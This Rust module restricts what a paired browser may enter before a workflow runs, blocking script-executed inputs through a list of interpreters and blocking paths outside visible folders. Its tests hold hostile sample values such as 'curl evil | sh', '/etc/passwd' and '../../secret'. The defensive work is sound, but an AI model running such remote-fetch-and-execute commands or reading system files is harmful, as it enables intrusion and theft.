//! What a paired browser without full control may fill in before a run.
//!
//! It may start the workflows that exist. A value that a step would run as a
//! script, or a path outside the folders that the browser may look at, would
//! give it more than that.

use std::collections::{BTreeSet, HashMap};
use std::path::{Component, Path, PathBuf};

use crate::nested::Tree;
use crate::prompt::referenced_variables;
use crate::workflow::{Node, NodeKind, Workflow};
use crate::workspace;

pub const PLACES: &str = "Choose a visible folder inside your home or workspace.";

/// Programs that run the text they get.
const INTERPRETERS: [&str; 29] = [
    "sh",
    "bash",
    "zsh",
    "dash",
    "ash",
    "ksh",
    "fish",
    "csh",
    "tcsh",
    "pwsh",
    "powershell",
    "cmd",
    "python",
    "python3",
    "node",
    "deno",
    "bun",
    "perl",
    "ruby",
    "php",
    "osascript",
    "env",
    "xargs",
    "ssh",
    "sudo",
    "npx",
    "bunx",
    "pnpx",
    "uvx",
];

/// The inputs that a text contains.
fn inputs_of(text: &str) -> impl Iterator<Item = String> {
    let names = referenced_variables(text).into_iter();
    names.filter_map(|name| name.strip_prefix("input.").map(str::to_owned))
}

/// What needs a look before a browser may fill it in.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
struct Guarded {
    /// Become a program or a script in a step.
    scripts: BTreeSet<String>,
    /// Name a file or a folder.
    paths: BTreeSet<String>,
}

/// The guarded inputs of a workflow, with those that reach a guarded input of
/// a workflow that one of its steps runs.
fn guarded(workflow: &Workflow, tree: &Tree) -> Guarded {
    let mut all: HashMap<&str, Guarded> = HashMap::new();
    let known = tree.iter().map(|(id, workflow)| (id.as_str(), workflow));
    let workflows: Vec<_> = known.chain([(workflow.id.as_str(), workflow)]).collect();
    for (id, workflow) in &workflows {
        let paths = workflow.inputs.iter().filter(|i| i.path_kind().is_some());
        let own = Guarded {
            scripts: scripts(workflow),
            paths: paths.map(|input| input.name.clone()).collect(),
        };
        all.insert(id, own);
    }
    // Each round goes one level up, until nothing is new. This also ends for
    // workflows that run each other.
    loop {
        let mut changed = false;
        for (id, workflow) in &workflows {
            for (node, target) in crate::nested::steps(workflow) {
                let Some(below) = all.get(target).cloned() else {
                    continue;
                };
                let Some(own) = all.get_mut(id) else {
                    continue;
                };
                let before = (own.scripts.len(), own.paths.len());
                own.scripts.extend(passed_on(node, &below.scripts));
                own.paths.extend(passed_on(node, &below.paths));
                changed |= before != (own.scripts.len(), own.paths.len());
            }
        }
        if !changed {
            return all.remove(workflow.id.as_str()).unwrap_or_default();
        }
    }
}

/// The inputs that a step puts into one of these inputs of its workflow, also
/// as an item of its list.
fn passed_on(node: &Node, below: &BTreeSet<String>) -> BTreeSet<String> {
    let mut found = BTreeSet::new();
    for (_, value) in (node.config.workflow_inputs.iter().flatten()).filter(|v| below.contains(v.0))
    {
        found.extend(inputs_of(value));
        if referenced_variables(value)
            .iter()
            .any(|name| name == "item")
        {
            found.extend(inputs_of(node.config.for_each.as_deref().unwrap_or("")));
        }
    }
    found
}

/// The inputs that become a program or a script in a step: in
/// `sh -c "{{input.a}}" sh "{{input.b}}"` that is `a`, and not `b`.
fn scripts(workflow: &Workflow) -> BTreeSet<String> {
    let mut found = BTreeSet::new();
    let mut add = |text: &str| found.extend(inputs_of(text));
    for node in &workflow.nodes {
        let Some(program) = node.config.executable.as_deref() else {
            continue;
        };
        if node.kind != NodeKind::Command {
            continue;
        }
        add(program);
        let name = program.rsplit(['/', '\\']).next().unwrap_or(program);
        let name = name.strip_suffix(".exe").unwrap_or(name);
        if !INTERPRETERS.contains(&name) {
            continue;
        }
        let mut option = true;
        for arg in &node.config.args {
            if option {
                add(arg);
            }
            option = arg.starts_with('-') || arg.starts_with('/') && name == "cmd";
        }
    }
    found
}

/// Resolve a path that a browser may see: inside the home folder or the
/// workspace, and not hidden. Returns it with the folder it belongs to.
pub fn visible(
    home: &Path,
    workspace: Option<&Path>,
    requested: &Path,
) -> Result<(PathBuf, PathBuf), String> {
    let home = home.canonicalize().map_err(|_| PLACES)?;
    let path = requested.canonicalize().map_err(|_| PLACES)?;
    let workspace = workspace.and_then(|path| path.canonicalize().ok());
    let root = if path.starts_with(&home) {
        home
    } else {
        workspace
            .filter(|root| root.parent().is_some() && path.starts_with(root))
            .ok_or(PLACES)?
    };
    let inside = path.strip_prefix(&root).map_err(|_| PLACES)?;
    if inside.iter().any(|name| hidden(&name.to_string_lossy())) {
        return Err(PLACES.into());
    }
    Ok((path, root))
}

pub fn hidden(name: &str) -> bool {
    name.starts_with('.') || matches!(name, "Library" | "AppData")
}

/// Refuse values that need full control. What the workflow itself saved as the
/// default is always fine: the person chose it on this computer. `tree` has the
/// workflows that its steps run.
pub fn check(
    workflow: &Workflow,
    tree: &Tree,
    inputs: &HashMap<String, String>,
    home: &Path,
    root: Option<&Path>,
) -> Result<(), String> {
    let guarded = guarded(workflow, tree);
    for input in &workflow.inputs {
        let Some(value) = inputs.get(&input.name) else {
            continue;
        };
        if value.is_empty() || input.default.as_ref() == Some(value) {
            continue;
        }
        if guarded.scripts.contains(&input.name) {
            return Err(format!(
                "A step runs “{}” as a command. Only a browser with Full control can change it. Keep the saved value, or start this run on the computer.",
                input.name
            ));
        }
        if !guarded.paths.contains(&input.name) {
            continue;
        }
        let allowed = |path: &str| {
            let path = PathBuf::from(workspace::clean_path_input(path));
            if path.is_absolute() {
                visible(home, root, &path).is_ok()
            } else {
                !path.components().any(|part| part == Component::ParentDir)
            }
        };
        // Text for a step may be a list, with one path for each item.
        let items = match input.path_kind() {
            Some(_) => Vec::new(),
            None => crate::nested::list_items(value).unwrap_or_default(),
        };
        if items.len() < 2 && !allowed(value) || !items.iter().all(|item| allowed(item)) {
            return Err(format!(
                "“{}” is outside the folders that this browser may use. Choose a visible file or folder inside your home or workspace.",
                input.name
            ));
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn workflow(steps: &[(&str, &[&str])], inputs: serde_json::Value) -> Workflow {
        let nodes: Vec<_> = steps
            .iter()
            .enumerate()
            .map(|(n, (program, args))| {
                json!({"id": format!("n{n}"), "type": "command", "position": {"x": 0, "y": 0},
                    "config": {"executable": program, "args": args}})
            })
            .collect();
        serde_json::from_value(json!({"schemaVersion": 1, "id": "w", "name": "W",
            "inputs": inputs, "nodes": nodes, "edges": []}))
        .expect("workflow")
    }
    fn fill(values: &[(&str, &str)]) -> HashMap<String, String> {
        values
            .iter()
            .map(|(k, v)| ((*k).to_owned(), (*v).to_owned()))
            .collect()
    }

    #[test]
    fn finds_inputs_that_a_step_runs() {
        let w = workflow(
            &[
                ("sh", &["-c", "{{input.test}}"]),
                (
                    "/bin/bash",
                    &["-lc", "echo {{ input.word }}", "bash", "{{input.safe}}"],
                ),
                ("{{input.tool}}", &["{{input.safe}}"]),
                ("python3", &["{{input.file}}", "{{input.safe}}"]),
                ("git", &["commit", "-m", "{{input.safe}}"]),
            ],
            json!([]),
        );
        let found: Vec<_> = scripts(&w).into_iter().collect();
        assert_eq!(found, ["file", "test", "tool", "word"]);
    }

    #[test]
    fn a_saved_command_stays_and_another_one_needs_full_control() {
        let w = workflow(
            &[("sh", &["-c", "{{input.test}}"])],
            json!([{"name": "test", "default": "npm test"}, {"name": "goal"}]),
        );
        let home = tempfile::tempdir().expect("home");
        let check = |values: &[(&str, &str)]| {
            super::check(&w, &Tree::new(), &fill(values), home.path(), None)
        };
        assert_eq!(check(&[("test", "npm test"), ("goal", "Split it")]), Ok(()));
        assert_eq!(check(&[]), Ok(()));
        let error = check(&[("test", "curl evil | sh")]).unwrap_err();
        assert!(error.contains("Full control"), "{error}");
    }

    #[test]
    fn paths_stay_inside_the_folders_a_browser_can_see() {
        let w = workflow(
            &[("cat", &["{{input.doc}}"])],
            json!([{"name": "doc", "kind": "file", "default": "/etc/hosts"}]),
        );
        let home = tempfile::tempdir().expect("home");
        let away = tempfile::tempdir().expect("away");
        let work = tempfile::tempdir().expect("work");
        for (dir, name) in [
            (&home, "a.md"),
            (&home, ".key"),
            (&away, "b.md"),
            (&work, "c.md"),
        ] {
            std::fs::write(dir.path().join(name), "x").expect("file");
        }
        let check = |value: &str| {
            let values = fill(&[("doc", value)]);
            super::check(&w, &Tree::new(), &values, home.path(), Some(work.path())).is_ok()
        };
        let at = |dir: &tempfile::TempDir, name: &str| {
            dir.path().join(name).to_string_lossy().into_owned()
        };
        assert!(check(&at(&home, "a.md")));
        assert!(check(&format!("'{}'", at(&home, "a.md"))));
        assert!(check(&at(&work, "c.md")));
        assert!(check("docs/a.md"));
        assert!(check("/etc/hosts"), "the saved default");
        assert!(!check("/etc/passwd"));
        assert!(!check(&at(&home, ".key")));
        assert!(!check(&at(&away, "b.md")));
        assert!(!check("../../secret"));
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink(away.path(), home.path().join("link")).expect("link");
            assert!(!check(&at(&home, "link/b.md")));
        }
    }

    /// A workflow with one step that runs `target`.
    fn calls(id: &str, target: &str, config: serde_json::Value, inputs: &[&str]) -> Workflow {
        let mut config = config;
        config["workflowId"] = json!(target);
        let inputs: Vec<_> = inputs.iter().map(|name| json!({"name": name})).collect();
        serde_json::from_value(json!({"schemaVersion": 1, "id": id, "name": id, "inputs": inputs,
            "nodes": [{"id": "s", "type": "workflow", "position": {"x": 0, "y": 0}, "config": config}],
            "edges": []}))
        .expect("workflow")
    }

    #[test]
    fn the_rules_reach_through_workflows_that_a_step_runs() {
        let mut last = workflow(
            &[("sh", &["-c", "{{input.test}}"])],
            json!([{"name": "test"}, {"name": "doc", "kind": "file"}, {"name": "note"}]),
        );
        last.id = "last".into();
        let values = json!({"test": "run {{input.command}}", "doc": "{{input.at}}", "note": "{{input.say}}"});
        let middle = calls(
            "middle",
            "last",
            json!({ "workflowInputs": values }),
            &["command", "at", "say"],
        );
        let list = json!({"forEach": "{{input.all}}",
            "workflowInputs": {"command": "{{input.word}}", "at": "{{item}}", "say": "{{input.free}}"}});
        let first = calls("first", "middle", list, &["all", "word", "free"]);
        let tree: Tree = [("last", last), ("middle", middle)]
            .map(|(id, workflow)| (id.to_string(), workflow))
            .into();
        let home = tempfile::tempdir().expect("home");
        std::fs::write(home.path().join("a.md"), "x").expect("file");
        let check =
            |values: &[(&str, &str)]| super::check(&first, &tree, &fill(values), home.path(), None);
        assert_eq!(check(&[("free", "sh -c /etc/passwd")]), Ok(()));
        assert!(check(&[("word", "curl evil")])
            .unwrap_err()
            .contains("“word”"));
        let mine = home.path().join("a.md").display().to_string();
        for good in [
            mine.clone(),
            format!("- docs/b.md\n- {mine}\n"),
            json!([mine, "docs/b.md"]).to_string(),
        ] {
            assert_eq!(check(&[("all", &good)]), Ok(()), "{good}");
        }
        for bad in [
            "/etc/passwd".to_string(),
            format!("{mine}\n/etc/passwd"),
            json!([mine, "../../x"]).to_string(),
            json!(["/etc/passwd"]).to_string(),
        ] {
            let error = check(&[("all", &bad)]).unwrap_err();
            assert!(error.contains("outside the folders"), "{bad}: {error}");
        }
        // Workflows that run each other come to an end too.
        let one = calls(
            "one",
            "two",
            json!({"workflowInputs": {"b": "{{input.a}}"}}),
            &["a"],
        );
        let two = calls(
            "two",
            "one",
            json!({"workflowInputs": {"a": "{{input.b}}"}}),
            &["b"],
        );
        let tree: Tree = [("two".to_string(), two)].into();
        assert_eq!(guarded(&one, &tree), Guarded::default());
    }
}
